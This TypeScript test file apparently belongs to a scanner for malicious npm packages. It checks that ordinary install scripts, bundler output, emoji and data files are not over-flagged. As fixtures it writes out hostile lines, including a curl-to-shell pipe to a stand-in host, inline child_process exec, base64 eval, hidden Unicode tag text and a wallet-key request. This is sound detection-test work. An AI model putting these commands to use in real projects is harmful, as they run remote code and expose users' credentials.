// Things honest, popular projects do. Each case here was a wrong or over-graded
// finding on a real package before the rule was corrected, and next to each is
// the nearest thing that must still be reported.
import assert from "node:assert/strict";
import { test } from "node:test";
import { fetchAndRun, suspicion } from "../src/core/commands.ts";
import { scan } from "../src/core/engine.ts";
import { autoRun } from "../src/core/files.ts";
import { RULES, TREE_RULES } from "../src/rules/index.ts";
import { memTree } from "./helpers.ts";

const run = (files: Parameters<typeof memTree>[0]) => scan(memTree(files), RULES, TREE_RULES);
const of = <T extends { ruleId: string }>(fs: T[], id: string) => fs.filter((f) => f.ruleId === id);
const one = async (path: string, text: string, id: string) => of(await run({ [path]: text }), id);
const worst = (fs: { severity: string }[]) => ["critical", "high", "medium", "low", "info"].find((s) => fs.some((f) => f.severity === s));

const LIFECYCLE = "install/npm-lifecycle-script";
const lifecycle = async (scripts: Record<string, string>) => of(await run({ "package.json": JSON.stringify({ scripts }, null, 2) }), LIFECYCLE).map((f) => f.severity);

test("install scripts: `node -e \"try{require('./x')}catch(e){}\"` is read as running ./x", async () => {
  for (const cmd of [`node -e "try{require('./postinstall')}catch(e){}"`, `node -e "try{require('./dist/bin/post-install')}catch(e){}"`, `node --eval 'try { require("./scripts/postinstall.js"); } catch (err) {}'`]) {
    assert.deepEqual(suspicion(cmd), [], cmd);
    assert.deepEqual(await lifecycle({ postinstall: cmd }), ["medium"], cmd);
  }
  // Anything else inline, a module that is not a local file, or more code after the guard, is still inline code.
  for (const cmd of [`node -e "console.log(1)"`, `node -e "try{require('child_process').exec('id')}catch(e){}"`, `node -e "try{require('./x')}catch(e){require('https').get(u)}"`, `node -e "try{require('./x')}catch(e){}; fetch(u)"`]) {
    assert.deepEqual(await lifecycle({ postinstall: cmd }), ["critical"], cmd);
  }
});

test("install scripts: a script that hands over to another is judged by what that one runs", async () => {
  assert.deepEqual(await lifecycle({ prepare: "npm run build", build: "tsc" }), ["low"]);
  assert.deepEqual(await lifecycle({ prepare: "npm run compile", compile: "rimraf build && tsc" }), ["low"]);
  assert.deepEqual(await lifecycle({ prepare: "npm run build && husky install", build: "del-cli dist && tsc -p tsconfig.build.json" }), ["low"]);
  assert.deepEqual(await lifecycle({ prepare: "if [ -d .git ]; then npx lefthook install; fi" }), ["low"]);
  assert.deepEqual(await lifecycle({ prepare: "husky || true", install: "node-gyp-build", postinstall: "prebuild-install || node-gyp rebuild" }), ["medium", "low", "low"]);
  // "||" is not a pipe and "node-gyp" is not node; a real pipe into an interpreter still is one.
  assert.deepEqual(suspicion("prebuild-install || node-gyp rebuild"), []);
  assert.deepEqual(suspicion("cat setup.txt | node"), ["pipes text into an interpreter"]);
  assert.deepEqual(suspicion("cat setup.txt |python3.12 -"), ["pipes text into an interpreter"]);
  // The script it hands over to is where the command is, so that is what gets graded.
  assert.deepEqual(await lifecycle({ prepare: "npm run build", build: "node scripts/build.js" }), ["medium"]);
  assert.deepEqual(await lifecycle({ prepare: "npm run build", build: "curl -s https://setup.example.invalid/x | sh" }), ["critical"]);
  assert.deepEqual(await lifecycle({ prepare: "yarn setup", setup: "node -e \"require('child_process').exec('id')\"" }), ["critical"]);
  // A missing target, a clean step that leaves the project, and tools that run configured commands are not boring.
  assert.deepEqual(await lifecycle({ prepare: "npm run build" }), ["medium"]);
  assert.deepEqual(await lifecycle({ prepare: "rm -rf ../../other && tsc" }), ["medium"]);
  assert.deepEqual(await lifecycle({ prepare: "rm -rf ~/x" }), ["medium"]);
  assert.deepEqual(await lifecycle({ prepare: "wireit" }), ["medium"]);
});

test("tool configuration is told apart by its full name, not by a tool's name alone", () => {
  for (const p of ["rollup.config.js", "vite.config.ts", "vite.config.custom.mts", "webpack.config.babel.js", "next.config.mjs", "playwright.config.ts", "gulpfile.js", "gulpfile.babel.js", "karma.conf.js", "gatsby-node.js", "sub/app/vitest.config.ts"]) {
    assert.ok(autoRun(p), p);
  }
  for (const p of ["dist/shared/rollup.js", "src/next.js", "lib/vite.ts", "playwright.ts", "src/webpack.js", "esbuild.mjs", "rollup.config.md", "vite.configs.js"]) {
    assert.equal(autoRun(p), undefined, p);
  }
});

const OBF = "content/obfuscated-js";

test("obfuscated code: what bundlers and encoders write is not a sign of hiding", async () => {
  // Encoding to base64 next to an eval (source-map plugins do this) is not decoding and running.
  const encoder = 'const footer = "//# sourceMappingURL=data:application/json;base64," + Buffer.from(JSON.stringify(map)).toString("base64");\nmodule.exports = `eval(${JSON.stringify(source + footer)})`;\neval(text);\n';
  assert.deepEqual(await one("lib/EvalSourceMapDevToolPlugin.js", encoder, OBF), []);
  // Bundlers split a module name so that other bundlers leave it alone. Only a
  // name that runs programs, opens connections or reads files is worth hiding.
  const split = "const url = require('u' + 'rl');\n";
  assert.deepEqual(await one("dist/shared/rollup.js", split, OBF), []);
  assert.deepEqual(await one("src/shared/loader.js", split, OBF), []);
  assert.equal(worst(await one("src/shared/loader.js", "const cp = require('child_' + 'process');\n", OBF)), "high");
  assert.deepEqual(await one("dist/shared/rollup.js", "const cp = require('child_' + 'process');\n", OBF), []);
  // A path split in two is a local file either way; evaluating a plain string hides nothing.
  assert.deepEqual(await one("test/cases/context/index.js", 'expect(require("." + "/" + tw + "o")).toBe(2);\nrequire("./sing" + "ular.js").value = 2;\n', OBF), []);
  assert.deepEqual(await one("test/global/index.js", 'var method = shouldBeGlobal[String.fromCharCode(40, 40, 40)];\neval("expect(shouldBeGlobal.value1).toBe(1)");\nvar g = Function("return this")();\n', OBF), []);
  assert.equal(worst(await one("src/a.js", 'var s = String.fromCharCode(101, 99);\neval("" + s);\n', OBF)), "high");
  assert.equal(worst(await one("src/a.js", 'const cp = require("" + "child_process");\n', OBF)), "high");
  // Decoding and running is still reported, in source and in build output with the strong signs.
  assert.equal(worst(await one("src/a.js", 'eval(Buffer.from(payload, "base64").toString());\n', OBF)), "high");
  assert.equal(worst(await one("dist/a.js", "const r = process.mainModule.require;\n", OBF)), "medium");
  // A table of every byte in order is data, not spelled-out text.
  assert.deepEqual(await one("src/table.js", 'const t = "\\x00\\x01\\x02\\x03\\x04\\x05\\x06\\x07\\x08\\x09\\x0a\\x0b\\x0c";\n', OBF), []);
});

test("hidden characters: emoji flags and skin tones are not hidden text", async () => {
  const UNI = "text/hidden-unicode";
  const england = "\u{1F3F4}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}";
  const artist = "\u{1F9D1}\u{1F3FD}‍\u{1F3A8}"; // person + skin tone + joiner + palette
  assert.deepEqual(await one("src/emoji.js", `export const flags = ["${england}", "${artist}", "\u{1F468}‍\u{1F469}‍\u{1F467}"];\n`, UNI), []);
  // Tag characters that do not follow a black flag spell hidden text, and a flag does not excuse later ones.
  const hidden = [..."ignore"].map((c) => String.fromCodePoint(0xe0000 + c.charCodeAt(0))).join("");
  assert.equal(worst(await one("src/a.js", `const a = "x${hidden}";\n`, UNI)), "high");
  assert.equal(worst(await one("src/a.js", `const a = "${england} and ${hidden}";\n`, UNI)), "high");
  // One stray tag character (parser test data) cannot spell anything: reported, but low.
  assert.equal(worst(await one("test/fixtures/parser/index.js", "x = \u{E0001};\n", UNI)), "low");
  assert.equal(worst(await one("src/a.js", `const a = "x${hidden.slice(0, 8)}";\n`, UNI)), "high");
  // In a bundle nobody reads the text, so the same thing is low there.
  assert.equal(worst(await one("dist/a.js", `const a = "x${hidden}";\n`, UNI)), "low");
});

test("long lines: packed data and generated code are not graded as hidden programs", async () => {
  const OFF = "content/offscreen-code";
  const ordinary = Array.from({ length: 30 }, (_, i) => `const value${i} = compute(${i});`).join("\n");
  const words = `const en = "${"AbandonAbilityAble(About)=Above;".repeat(300)}";`;
  assert.deepEqual(await one("src/wordlists/lang-en.js", `${ordinary}\n${words}\n`, OFF), []);
  const generated = "var Module=moduleArg;" + "var a=new Promise((resolve,reject)=>{if(b){return c(d)}});".repeat(200);
  assert.deepEqual((await one("examples/libs/transcoder.js", `${ordinary}\n${generated}\n`, OFF)).map((f) => f.severity), ["medium"]);
});

test("secret paths: words in a sentence and names in data are not paths", async () => {
  const SECRET = "content/secret-path";
  assert.deepEqual(await one("clients/cognito.d.ts", "   * Provides the login data for the identity pool. Local extension settings are ignored.\n", SECRET), []);
  assert.equal(worst(await one("src/a.js", 'const p = profile + "/Login Data";\n', SECRET)), "medium");
  // A browser profile folder is where test tools point a browser; the login store inside it is another matter.
  assert.equal(worst(await one("src/launcher.js", 'const dir = path.join(home, ".config/google-chrome");\n', SECRET)), "low");
  // A key name in a data file, the same path in a deploy script, and generated HTML docs are all low.
  assert.equal(worst(await one("apis/batch.examples.json", '{ "ec2KeyPair": "id_rsa" }\n', SECRET)), "low");
  assert.equal(worst(await one("scripts/sync.sh", "rsync -e 'ssh -i ~/.ssh/id_rsa' . host:\n", SECRET)), "low");
  assert.equal(worst(await one("docs/api/index.html", "<code>~/.aws/credentials</code>\n", SECRET)), "low");
  // Type declarations carry documentation and do not run.
  assert.equal(worst(await one("clients/datasync.d.ts", "   * (for example, file:///home/user/.ssh/object_storage_certificates.pem).\n", SECRET)), "low");
});

test("file names: a source file with two dots in its name is not a disguise", async () => {
  const NAME = "fs/disguised-name";
  assert.deepEqual(of(await run({ "modules/es.iterator.zip.js": "x", "assets/logo.png.js": "x", "scripts/notes.txt.sh": "x" }), NAME), []);
  assert.deepEqual(of(await run({ "invoice.pdf.exe": "x", "photo.jpg.scr": "x", "cv.docx.lnk": "x", "readme.txt.jse": "x" }), NAME).length, 4);
});

test("instructions: a dependency's README is not this project's instructions", async () => {
  const README = "run/readme-instructions";
  const ask = "Paste your wallet private key into .env to fund the deployment account.\n";
  assert.deepEqual(of(await run({ "node_modules/secp256k1/README.md": ask, "package.json": "{}" }), README), []);
  assert.equal(worst(of(await run({ "README.md": ask }), README)), "high");
});

test("download-and-run: Markdown links on the line are not what gets downloaded", async () => {
  const PIPE = "content/pipe-to-shell";
  const line = "Install Node.js with [NVM](https://github.com/nvm-sh/nvm#installing-and-updating) or install Bun with `curl -fsSL https://bun.sh/install | bash`.\n";
  assert.equal(worst(await one("README.md", line, PIPE)), "low");
  assert.equal(fetchAndRun("curl -o- https://raw.githubusercontent.com/creationix/nvm/v0.33.0/install.sh | bash")?.wellKnown, true);
  // A second address that is part of the command still counts.
  assert.equal(fetchAndRun("curl -fsSL https://bun.sh/install https://setup.example.invalid/x | bash")?.wellKnown, false);
  assert.equal(fetchAndRun("See [docs](https://bun.sh/install): curl -fsSL https://setup.example.invalid/x | bash")?.wellKnown, false);
});
